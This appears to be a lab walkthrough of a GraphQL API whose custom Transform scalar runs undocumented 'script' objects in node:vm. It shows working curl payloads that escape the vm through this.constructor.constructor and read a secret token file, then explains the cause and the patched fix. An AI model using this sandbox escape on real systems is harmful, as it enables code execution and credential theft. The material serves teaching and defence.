# Walkthrough: Automation preview, a custom scalar that takes more than a name (GQL-08)

**Engine:** node:vm on Node.js 22.23 (worker `api-gql-transform`) · **Account:** `priya.raman` ·
**API:** GraphQL, `http://127.0.0.1:8580/graphql`

## 1. A custom scalar

Sign in as `priya.raman` and copy the key from **My account → API access**. `automationPreview(event, transform)`
builds the body an automation would forward for the latest record of an event. `event` is an enum
(`INVOICE_PAID`, `INVOICE_OVERDUE`, `PURCHASE_REQUEST_APPROVED`); `transform` is not a `String` but a scalar of
its own:

```bash
curl -s http://127.0.0.1:8580/graphql -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' \
  -d '{"query":"{ __type(name: \"Transform\") { kind description } }"}' | jq -r '.data.__type.kind, .data.__type.description'
```

```
SCALAR
How an automation shapes an event record before it is forwarded: the name of a built-in transform (standard,
flat, minimal or slack) or a transform object exported from the automation designer, for example
{pick: ["invoice_number", "amount"]} or {rename: {invoice_number: "reference"}}.
```

A custom scalar decides for itself which values it accepts, and this one takes objects too.

## 2. A name, then an object

```bash
curl -s http://127.0.0.1:8580/graphql -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' \
  -d '{"query":"{ automationPreview(event: INVOICE_PAID, transform: \"standard\") { transform body } }"}'
```

```json
{"data":{"automationPreview":{"transform":"standard","body":{"event":"invoice.paid","data":{"invoice_number":"INV-2026-0173","customer":"Quayside Interiors","amount":1251.88,"currency":"GBP","paid_at":"2026-12-03T13:07:00Z","method":"CHAPS"}}}}}
```

```bash
curl -s http://127.0.0.1:8580/graphql -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' \
  -d '{"query":"{ automationPreview(event: INVOICE_PAID, transform: {pick: [\"invoice_number\", \"amount\"]}) { transform body } }"}'
```

```json
{"data":{"automationPreview":{"transform":"pick","body":{"event":"invoice.paid","data":{"invoice_number":"INV-2026-0173","amount":1251.88}}}}}
```

An object with a key it does not know lists the keys it does:

```bash
curl -s http://127.0.0.1:8580/graphql -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' \
  -d '{"query":"{ automationPreview(event: INVOICE_PAID, transform: {map: 1}) { body } }"}'
```

```json
{"errors":[{"message":"A transform object has exactly one key: pick, rename or script.","locations":[{"line":1,"column":3}],"path":["automationPreview"],"extensions":{"code":"INVALID_TRANSFORM"}}],"data":null}
```

## 3. The script transform

`script` is not documented. It takes JavaScript, and its value becomes the body:

```bash
curl -s http://127.0.0.1:8580/graphql -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' \
  -d '{"query":"{ automationPreview(event: INVOICE_PAID, transform: {script: \"({ ...record, gross: record.amount * 1.2 })\"}) { transform body } }"}'
```

```json
{"data":{"automationPreview":{"transform":"script","body":{"invoice_number":"INV-2026-0173","customer":"Quayside Interiors","amount":1251.88,"currency":"GBP","paid_at":"2026-12-03T13:07:00Z","method":"CHAPS","gross":1502.256}}}}
```

The script has `record` and `event` but no `process`. It runs in a `node:vm` context, whose global object is
created by the host: `this.constructor` is the host's `Object`, and its constructor is the host's `Function`,
which compiles code in the host realm:

```bash
curl -s http://127.0.0.1:8580/graphql -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' \
  -d '{"query":"{ automationPreview(event: INVOICE_PAID, transform: {script: \"typeof process + \\\" / \\\" + this.constructor.constructor(\\\"return process.version\\\")()\"}) { body } }"}'
```

```json
{"data":{"automationPreview":{"body":"undefined / v22.23.5"}}}
```

## 4. Read the node token

Send the transform object in a variable (the scalar accepts it there too):

```bash
curl -s http://127.0.0.1:8580/graphql -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' -d @- <<'EOF'
{"query": "query Preview($t: Transform) { automationPreview(event: INVOICE_PAID, transform: $t) { transform body } }",
 "variables": {"t": {"script": "this.constructor.constructor('return process')().mainModule.require('fs').readFileSync('/srv/worker/secrets/node-token', 'utf8')"}}}
EOF
```

```json
{"data":{"automationPreview":{"transform":"script","body":"0d94dd5e6f8dc1ef92174144dc6bd05a\n"}}}
```

The lab page reports *The rendering node's private token was read and returned by api.gql.transform*. The token
changes with every reset.

## 5. Why it works

The `Transform` scalar accepts strings and objects, as a literal and as a variable. `resolve_automation_preview()`
loads the latest record of the event and sends it with the transform to the automation service
(`api.gql.transform`). `vulnerablePreview()` interprets names and `pick`/`rename` objects as data, but still
honours the `script` objects of designer exports from before 3.0: it runs them with
`vm.runInNewContext(source, {event, record}, {timeout: 1000})`. `node:vm` gives the script a new global object
in the same process; it is not a security boundary.

## 6. The fix

Switch to the patched build and send the request from step 4 again:

```json
{"errors":[{"message":"Script transforms are no longer supported. Use a built-in transform or a pick or rename object.","locations":[{"line":1,"column":32}],"path":["automationPreview"],"extensions":{"code":"INVALID_TRANSFORM"}}],"data":null}
```

The `pick` transform from step 2 still works. `securePreview()` only knows the declarative transforms (a name,
`pick` and `rename`), interpreted as data, and nothing in a transform is run as JavaScript. A custom scalar needs
a strict shape: validate what it accepts, or use an input type.
